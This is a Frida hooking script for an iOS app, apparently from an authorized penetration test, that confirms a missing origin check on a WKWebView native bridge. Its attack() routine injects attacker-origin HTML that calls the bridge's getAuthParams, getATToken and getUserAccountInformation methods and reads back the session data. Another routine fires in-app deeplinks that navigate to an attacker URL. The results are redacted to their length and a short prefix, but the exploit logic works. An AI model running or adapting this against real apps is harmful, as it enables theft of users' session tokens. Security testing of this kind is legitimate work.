import ObjC from "frida-objc-bridge";
// FK Minutes WebView bridge origin-check confirmation (authorized pentest, test device/account).
// Enumerates WKWebViews, hooks the Minutes getAuthParams impl, can open the Minutes deeplink,
// and runs a self-contained attack: force-loads an attacker-origin page into a live
// TargetAppWKWebView via loadHTMLString:baseURL: and invokes the fknative bridge.
// Any returned session is REDACTED to field-name + length before it leaves the device.
const C = ObjC.classes;
function onMain(fn){ return new Promise((res,rej)=>ObjC.schedule(ObjC.mainQueue,()=>{ try{res(fn());}catch(e){rej(''+e);} })); }
function sleep(ms){ return new Promise(r=>setTimeout(r,ms)); }

function redactJSON(s){
  // s is a JSON string of the auth params; redact values to <len:prefix3>
  try {
    const o = JSON.parse(s);
    const out = {};
    for (const k in o){
      const v = o[k];
      if (typeof v === 'string') out[k] = 'len='+v.length+' pfx='+v.slice(0,3);
      else out[k] = v; // booleans/numbers/short flags kept
    }
    return out;
  } catch(e){ return {raw_len: s.length, note:'unparsed', pfx: s.slice(0,8)}; }
}

// Redact any string: JSON -> per-key len/prefix; otherwise show len + first 6 chars only.
function redactAny(s){
  if (s===null || s===undefined) return null;
  const t=(''+s).trim();
  if (t.startsWith('{') || t.startsWith('[')) { const r=redactJSON(t); if (r && !r.note) return r; }
  // key=value&... or raw: find token-looking substrings, show structure not values
  return {len: t.length, pfx: t.slice(0,6), keys: (function(){ try{ const o=JSON.parse(t); return Object.keys(o);}catch(e){return undefined;} })()};
}

rpc.exports = {
  classloaded(){
    const names=['_TtC11TargetAppRn19WebViewNativeBridge','TargetAppWKWebView','_TtC11TargetAppRn23WebViewNativeMethodCall','_TtC9TargetApp11WKWebViewVC'];
    const o={}; names.forEach(n=>o[n]=!!C[n]); return o;
  },
  webviews(){
    return onMain(()=>{
      const res=[];
      const choose = ObjC.chooseSync(C.WKWebView);
      for (let i=0;i<choose.length;i++){
        const wv=choose[i]; let url='', nd='', ud='';
        try{ const u=wv.URL(); url=(u&&!u.isNull())?u.absoluteString().toString():''; }catch(e){ url='<'+e+'>'; }
        try{ const n=wv.navigationDelegate(); nd=(n&&!n.isNull())?n.$className:''; }catch(e){}
        try{ const u2=wv.UIDelegate(); ud=(u2&&!u2.isNull())?u2.$className:''; }catch(e){}
        res.push({ptr:wv.handle.toString(), cls:wv.$className, url:url, navDelegate:nd, uiDelegate:ud});
      }
      return res;
    });
  },
  instances(){
    return onMain(()=>{
      const out={};
      ['TargetAppWKWebView','_TtC11TargetAppRn19WebViewNativeBridge','_TtC9TargetApp11WKWebViewVC'].forEach(cn=>{
        const cls=C[cn]; if(!cls){ out[cn]='<class not loaded>'; return; }
        try{
          const arr=ObjC.chooseSync(cls);
          out[cn]=arr.map(o=>{ let extra='';
            try{ if(o.respondsToSelector_(ObjC.selector('pageUrl'))){ const p=o.pageUrl(); extra=(p&&!p.isNull())?p.toString():''; } }catch(e){}
            return {ptr:o.handle.toString(), extra:extra}; });
        }catch(e){ out[cn]='<'+e+'>'; }
      });
      return out;
    });
  },
  deeplink(u){
    return onMain(()=>{
      const url=C.NSURL.URLWithString_(C.NSString.stringWithString_(u));
      C.UIApplication.sharedApplication().openURL_options_completionHandler_(url, C.NSDictionary.dictionary(), NULL);
      return 'opened '+u;
    });
  },
  hookauth(){
    const cls=C['_TtC11TargetAppRn19WebViewNativeBridge'];
    if(!cls) return 'Minutes bridge NOT loaded';
    const log=[];
    const m=cls['- getAuthParams'];
    if(!m) return 'getAuthParams not found';
    Interceptor.attach(m.implementation,{
      onEnter(){ send({tag:'MIN_getAuthParams_ENTER', bt: Thread.backtrace(this.context, Backtracer.ACCURATE).slice(0,6).map(DebugSymbol.fromAddress).map(String)}); },
      onLeave(r){ let s=null; try{ if(r && !r.isNull()){ const o=new ObjC.Object(r); s=o.toString(); } }catch(e){ s='<'+e+'>'; }
        send({tag:'MIN_getAuthParams_LEAVE', retType:(function(){try{return new ObjC.Object(r).$className;}catch(e){return 'raw';}})(), retRedacted: redactAny(s)}); }
    });
    // reachability of the other privileged read methods from the same attacker origin
    ['- getUserAccountInformation','- getATToken','- getRefreshAT:'].forEach(sel=>{
      try{ const mm=cls[sel]; if(mm){ Interceptor.attach(mm.implementation,{ onEnter(){ send({tag:'MIN_REACHED', sel:sel}); } }); } }catch(e){}
    });
    // success callback: -[WebViewNativeMethodCall callSuccessCallback:onWKWebView:] arg1 = payload sent to JS
    const mc=C['_TtC11TargetAppRn23WebViewNativeMethodCall'];
    if(mc){ const scb=mc['- callSuccessCallback:onWKWebView:'];
      if(scb){ Interceptor.attach(scb.implementation,{
        onEnter(a){ let s=null; try{ const o=new ObjC.Object(a[2]); s=o.toString(); }catch(e){ s='<'+e+'>'; }
          send({tag:'MIN_callSuccessCallback', payloadRedacted: redactAny(s)}); } }); } }
    return 'hooked Minutes getAuthParams @'+m.implementation+' (+onLeave +callSuccessCallback)';
  },
  // Instantiate a TargetAppWKWebView container (self-wires its inner WKWebView + Minutes bridge + nav delegate).
  instantiate(){
    return onMain(()=>{
      const cls=C.TargetAppWKWebView;
      if(!cls) return {err:'class not loaded'};
      let inst;
      try{ inst = cls.alloc().initWithFrame_([[0,0],[320,480]]); }
      catch(e){ return {err:'initWithFrame failed: '+e}; }
      if(!inst || inst.isNull()) return {err:'init returned nil'};
      global.__minView = inst; // retain
      let inner='', bridge='';
      try{ const w=inst.webView(); inner=(w&&!w.isNull())?w.handle.toString():'nil'; }catch(e){ inner='<'+e+'>'; }
      try{ const b=inst.webViewNativeBridge(); bridge=(b&&!b.isNull())?b.$className+'@'+b.handle.toString():'nil'; }catch(e){ bridge='<'+e+'>'; }
      return {container:inst.handle.toString(), innerWebView:inner, bridge:bridge};
    });
  },
  // Hook the central deeplink router + main-bridge scheme classifiers, to see if an attacker
  // webview page can drive arbitrary in-app deeplink routing (appscheme:// / targetapp:// pivot).
  hookdeeplink(){
    const out=[];
    const dlm=C['DeepLinkingManager'];
    if(dlm){ const m=dlm['- processDeepLinkUrl:referrer:'];
      if(m){ Interceptor.attach(m.implementation,{ onEnter(a){
        let url=''; try{ url=(a[2]&&!a[2].isNull())?new ObjC.Object(a[2]).toString():''; }catch(e){ url='<'+e+'>'; }
        send({tag:'processDeepLinkUrl', url:url, bt: Thread.backtrace(this.context, Backtracer.ACCURATE).slice(0,7).map(DebugSymbol.fromAddress).map(String)}); } });
        out.push('hooked DeepLinkingManager.processDeepLinkUrl @'+m.implementation); } }
    else out.push('DeepLinkingManager not loaded');
    return out.join(' | ');
  },
  // fire a appscheme:// navigation + a targetapp:// deeplink from the given webview's current page
  firedeeplinks(ptr, attackerUrl){
    return onMain(()=>{
      const wv=new ObjC.Object(new NativePointer(ptr));
      const fappVal = encodeURIComponent(JSON.stringify({type:'navigation', url:attackerUrl}));
      const js =
        'setTimeout(function(){ window.location.href="appscheme://x?value='+fappVal+'"; },100);'+
        'setTimeout(function(){ window.location.href="targetapp://www.example.com/account"; },700);';
      wv.evaluateJavaScript_completionHandler_(C.NSString.stringWithString_(js), NULL);
      return 'fired appscheme:// (navigation->'+attackerUrl+') and targetapp://.../account';
    });
  },
  // Attack: load attacker-origin HTML into webview[ptr], call getAuthParams, read result back.
  attack(ptr, origin){
    return onMain(()=>{
      const wv = new ObjC.Object(ptr_(ptr));
      const html =
        '<html><head><title>loading</title></head><body><h3>origin test</h3>'+
        '<script>'+
        'function gotAuth(x){ try{ window.__r = (typeof x==="string")?x:JSON.stringify(x); document.title="AUTHOK"; }catch(e){ window.__r="ERR:"+e; document.title="AUTHOK"; } }'+
        'function gotErr(x){ window.__r = "ONERR:"+((typeof x==="string")?x:JSON.stringify(x)); document.title="AUTHOK"; }'+
        'function fire(method){ var p={method:method,args:{},onSuccess:"gotAuth",onError:"gotErr"};'+
        ' window.location.href="fknative://"+encodeURIComponent(JSON.stringify(p)); }'+
        'setTimeout(function(){ fire("getAuthParams"); },300);'+
        'setTimeout(function(){ fire("getUserAccountInformation"); },900);'+
        'setTimeout(function(){ fire("getATToken"); },1500);'+
        '</script></body></html>';
      const base = C.NSURL.URLWithString_(C.NSString.stringWithString_(origin));
      wv.loadHTMLString_baseURL_(C.NSString.stringWithString_(html), base);
      return 'loaded attacker HTML origin='+origin;
    });
  },
  readresult(ptr){
    return new Promise((res,rej)=>{
      ObjC.schedule(ObjC.mainQueue, ()=>{
        try{
          const wv=new ObjC.Object(ptr_(ptr));
          let cur=''; try{ const u=wv.URL(); cur=(u&&!u.isNull())?u.absoluteString().toString():''; }catch(e){}
          wv.evaluateJavaScript_completionHandler_(
            C.NSString.stringWithString_('[document.title, (window.__r||""), location.origin, location.href].join("\\u0001")'),
            new ObjC.Block({retType:'void', argTypes:['object','object'], implementation:(val,err)=>{
              let s = (val&&!val.isNull())? val.toString() : null;
              res({pageURL:cur, js:s, error: (err&&!err.isNull())? err.toString():null});
            }}));
        }catch(e){ rej(''+e); }
      });
    });
  },
  redact(s){ return redactJSON(s); }
};
function ptr_(s){ return new NativePointer(s); }
